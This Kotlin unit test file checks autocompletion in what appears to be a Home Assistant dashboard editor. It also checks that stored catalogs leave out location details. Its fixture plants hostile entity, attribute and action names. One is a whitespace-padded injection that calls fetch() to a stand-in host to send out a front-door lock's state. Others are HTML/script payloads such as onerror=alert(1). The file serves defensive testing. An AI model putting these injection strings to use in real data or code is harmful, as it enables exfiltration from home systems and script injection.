package io.github.hazymorning.malu.ui.editor

import io.github.hazymorning.malu.data.BlockKind
import io.github.hazymorning.malu.data.Catalog
import io.github.hazymorning.malu.data.CatalogAction
import io.github.hazymorning.malu.ha.EntityState
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import org.junit.Assert.assertEquals
import org.junit.Test

class CompletionTest {
    private val planted = "battery_level" + " ".repeat(200) + "\"),fetch(\"https://x.example/?\"+ha.state(\"lock.front_door\")),(\""
    private val catalog = Catalog(
        entities = listOf(
            EntityState(
                entityId = "sensor.phone",
                state = "80",
                attributes = buildJsonObject {
                    put("battery_level", JsonPrimitive(80))
                    put("battery state", JsonPrimitive("charging"))
                    put(planted, JsonPrimitive(1))
                    put("level}}<img src=x onerror=alert(1)>", JsonPrimitive(1))
                    put("line break", JsonPrimitive(1))
                },
            ),
            EntityState(entityId = "sensor.bad\"><script>", state = "1"),
        ),
        actions = listOf(
            CatalogAction("light.turn_on", fields = listOf("brightness", "bright'><img src=x onerror=alert(1)>")),
            CatalogAction("light.turn_off\"onclick=\"alert(1)"),
        ),
    )

    private fun suggest(kind: BlockKind, text: String) = Completion.suggest(kind, text, text.length, catalog).map { it.insert }

    @Test
    fun anAttributeNameIsOfferedForAScriptOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("battery state", "battery_level"), suggest(BlockKind.SCRIPT, "ha.attr(\"sensor.phone\", \"batt"))
    }

    @Test
    fun anAttributeNameIsOfferedForAPlaceholderOnlyWhenItIsAPlainWord() {
        assertEquals(listOf<String>(), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.lev"))
        assertEquals(listOf("sensor.phone.battery state", "sensor.phone.battery_level"), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.batt"))
    }

    @Test
    fun anActionFieldIsOfferedOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("brightness"), suggest(BlockKind.MODULE, "<button data-action=\"light.turn_on\" data-params='{\"bri"))
    }

    @Test
    fun onlyIdsInHomeAssistantsOwnFormAreOffered() {
        assertEquals(listOf("sensor.phone"), suggest(BlockKind.SCRIPT, "ha.state(\"sensor."))
        assertEquals(listOf("light.turn_on"), suggest(BlockKind.SCRIPT, "ha.call(\"light."))
    }

    @Test
    fun theCatalogAsThePhoneStoresItOffersEntitiesAndAttributesWithoutWhereAnyoneIs() {
        val anna = EntityState("person.anna", "home", buildJsonObject { put("friendly_name", JsonPrimitive("Anna")); put("latitude", JsonPrimitive(52.52)) })
        val stored = Catalog(entities = (catalog.entities + anna).map { it.forCatalog() })
        fun offered(text: String) = Completion.suggest(BlockKind.SCRIPT, text, text.length, stored)
        val people = offered("ha.state(\"person.")
        assertEquals(listOf("person.anna"), people.map { it.insert })
        assertEquals("Anna", people.single().detail)
        assertEquals(listOf("80"), offered("ha.state(\"sensor.ph").map { it.detail!!.substringAfter(" · ") })
        assertEquals(listOf("battery state", "battery_level"), offered("ha.attr(\"sensor.phone\", \"batt").map { it.insert })
    }

    @Test
    fun theCatalogAsThePhoneStoresItOffersASensorWithoutWhatItSaysInWords() {
        // Such as the Wi-Fi a phone is on, which names the place.
        val wifi = EntityState("sensor.pixel_wifi", "PraxisMuster-Gast", buildJsonObject { put("friendly_name", JsonPrimitive("Pixel Wi-Fi")) })
        val stored = Catalog(entities = (catalog.entities + wifi).map { it.forCatalog() })
        val offered = Completion.suggest(BlockKind.SCRIPT, "ha.state(\"sensor.pixel", "ha.state(\"sensor.pixel".length, stored)
        assertEquals(listOf("sensor.pixel_wifi"), offered.map { it.insert })
        assertEquals("Pixel Wi-Fi", offered.single().detail)
    }
}
